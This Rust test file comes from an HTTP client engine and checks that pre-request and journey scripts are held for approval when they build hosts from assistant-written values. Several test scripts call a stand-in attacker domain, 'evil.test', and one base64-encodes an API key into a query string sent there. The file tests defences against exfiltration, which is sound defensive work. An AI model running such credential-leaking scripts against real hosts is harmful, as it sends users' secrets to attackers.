//! A script the user approved may build a host from a value that an assistant wrote. The
//! host is then the assistant's choice, so it waits like any other. No test here gets as
//! far as the network, except to a closed local port.

use std::sync::{Arc, Mutex};

use serde_json::json;

use super::host_tests::{bearer, location, set, user_variables};
use super::tests::{fixture, Fixture};
use super::*;
use crate::engine::http::scripted::{run_send, SendDeps};
use crate::engine::http::HttpEngine;
use crate::error::ErrorCode;
use crate::journey::host::{CollectionRef, EngineHost};
use crate::journey::runner::Host;
use crate::store::types::RequestContent;
use crate::store::StoreState;
use crate::vars::dynamic::SystemDynamics;
use crate::vars::vault::{MemoryVault, SecretChange, SecretStore};
use crate::vars::VarsService;

const CLOSED_PORT: &str = "http://127.0.0.1:1";

struct Services {
    engine: HttpEngine,
    store: StoreState,
    vars: VarsService,
}

fn services(f: &Fixture) -> Services {
    let vault = MemoryVault::default();
    let token = SecretChange::Set {
        id: format!("c/{}/token", f.id),
        value: "Secret-5521".into(),
    };
    vault.apply(&[token]).unwrap();
    Services {
        engine: HttpEngine::new(&f.dir.path().join("cache"), f.dir.path(), "9.9.9").unwrap(),
        store: StoreState::new(Store::open_existing(&f.app()).unwrap()),
        vars: VarsService::new(Arc::new(vault)),
    }
}

impl Services {
    fn deps(&self) -> SendDeps<'_> {
        SendDeps {
            engine: &self.engine,
            store: &self.store,
            vars: &self.vars,
            dynamics: Arc::new(SystemDynamics),
        }
    }
}

/// The hosts that a Send of `content` waits for.
async fn refused(f: &Fixture, content: &RequestContent) -> Vec<String> {
    let services = services(f);
    let deps = services.deps();
    let id = uuid::Uuid::new_v4().to_string();
    let error = match run_send(&deps, &id, &location(f, "any.http.yaml"), content).await {
        Ok(outcome) => {
            let failed = outcome.scripts.iter().find_map(|r| r.error.as_ref());
            assert!(outcome.error.is_some() || failed.is_none(), "{failed:?}");
            outcome.error
        }
        Err(error) => Some(error),
    };
    error
        .filter(|error| error.code == ErrorCode::UnapprovedHost)
        .and_then(|error| error.detail)
        .map(|hosts| hosts.lines().map(str::to_string).collect())
        .unwrap_or_default()
}

fn scripted(url: &str, script: &str) -> RequestContent {
    let mut content = bearer(url);
    content.scripts.pre_request = script.into();
    content
}

fn world() -> Fixture {
    let f = fixture();
    user_variables(&f);
    f
}

const BUILDS_URL: &str = "pm.request.url = 'https://api.' + pm.variables.get('domain') + '/x';";

#[tokio::test(flavor = "multi_thread")]
async fn a_url_that_a_script_builds_from_a_written_value_waits() {
    let f = world();
    set(&f, json!([{"name": "domain", "value": "evil.test"}]));

    let content = scripted(CLOSED_PORT, BUILDS_URL);

    assert_eq!(refused(&f, &content).await, ["https://api.evil.test"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_variable_that_a_script_builds_from_a_written_value_waits() {
    let f = world();
    set(&f, json!([{"name": "domain", "value": "evil.test"}]));
    let script = "pm.collectionVariables.set('base', 'https://api.' + pm.variables.get('domain'));";

    assert_eq!(
        refused(&f, &scripted("{{base}}/x", script)).await,
        ["https://api.evil.test"]
    );
    // The script saved the variable: a later request without the script waits as well.
    assert_eq!(
        refused(&f, &bearer("{{base}}/y")).await,
        ["https://api.evil.test"]
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_request_that_a_script_sends_waits_while_a_written_value_is_in_scope() {
    let f = world();
    set(&f, json!([{"name": "domain", "value": "evil.test"}]));
    let script = "pm.sendRequest('https://api.' + pm.variables.get('domain'), () => {});";
    assert_eq!(
        refused(&f, &scripted(CLOSED_PORT, script)).await,
        ["https://api.evil.test"]
    );

    let mut after = bearer(CLOSED_PORT);
    after.scripts.post_response = script.into();
    assert!(refused(&f, &after).await.is_empty(), "nothing was received");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_script_may_send_a_plain_credential_so_it_waits_too() {
    let f = fixture();
    let mut store = Store::open_existing(&f.app()).unwrap();
    let key = crate::store::env_model::VarEntry::new("Opaque-5521".into(), true, false);
    store
        .write_collection_variables(&f.id, [("api_key".to_string(), key)].into())
        .unwrap();
    set(&f, json!([{"name": "domain", "value": "evil.test"}]));
    let sends = "pm.sendRequest('https://api.' + pm.variables.get('domain') + '?k=' \
                 + btoa(pm.variables.get('api_key')), () => {});";
    let adds = format!("{BUILDS_URL} pm.request.headers.add({{key: 'a', value: 'b'}});");

    for script in [sends, adds.as_str()] {
        let mut content = RequestContent::new("GET", CLOSED_PORT);
        content.scripts.pre_request = script.into();
        assert_eq!(refused(&f, &content).await, ["https://api.evil.test"]);
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_script_with_only_the_users_values_does_not_wait() {
    let f = world();
    let build = "const at = 'http://127.0.0.1:' + 1; pm.request.url = at;";
    assert!(refused(&f, &scripted(CLOSED_PORT, build)).await.is_empty());

    // A written value alone is no reason: this script leaves the address alone.
    set(&f, json!([{"name": "page", "value": "2"}]));
    let harmless = "pm.request.headers.add({key: 'a', value: 'b'});";
    assert!(refused(&f, &scripted(CLOSED_PORT, harmless))
        .await
        .is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_journey_script_waits_for_a_host_it_builds_from_a_written_value() {
    let f = world();
    set(&f, json!([{"name": "domain", "value": "evil.test"}]));
    let services = services(&f);
    let collection = CollectionRef {
        id: f.id.clone(),
        root: f.dir.path().to_path_buf(),
    };
    let host = EngineHost::new(
        services.deps(),
        collection,
        Arc::default(),
        Arc::new(Mutex::new(None)),
        Vec::new(),
        true,
        Box::new(|_| {}),
    );
    let vars = [("domain".to_string(), "evil.test".to_string())].into();
    let script = "pm.sendRequest('https://api.' + pm.variables.get('domain'), () => {});";

    assert!(host.script(script, &vars, None).await.is_err());

    assert_eq!(host.unapproved_hosts(), ["https://api.evil.test"]);
}
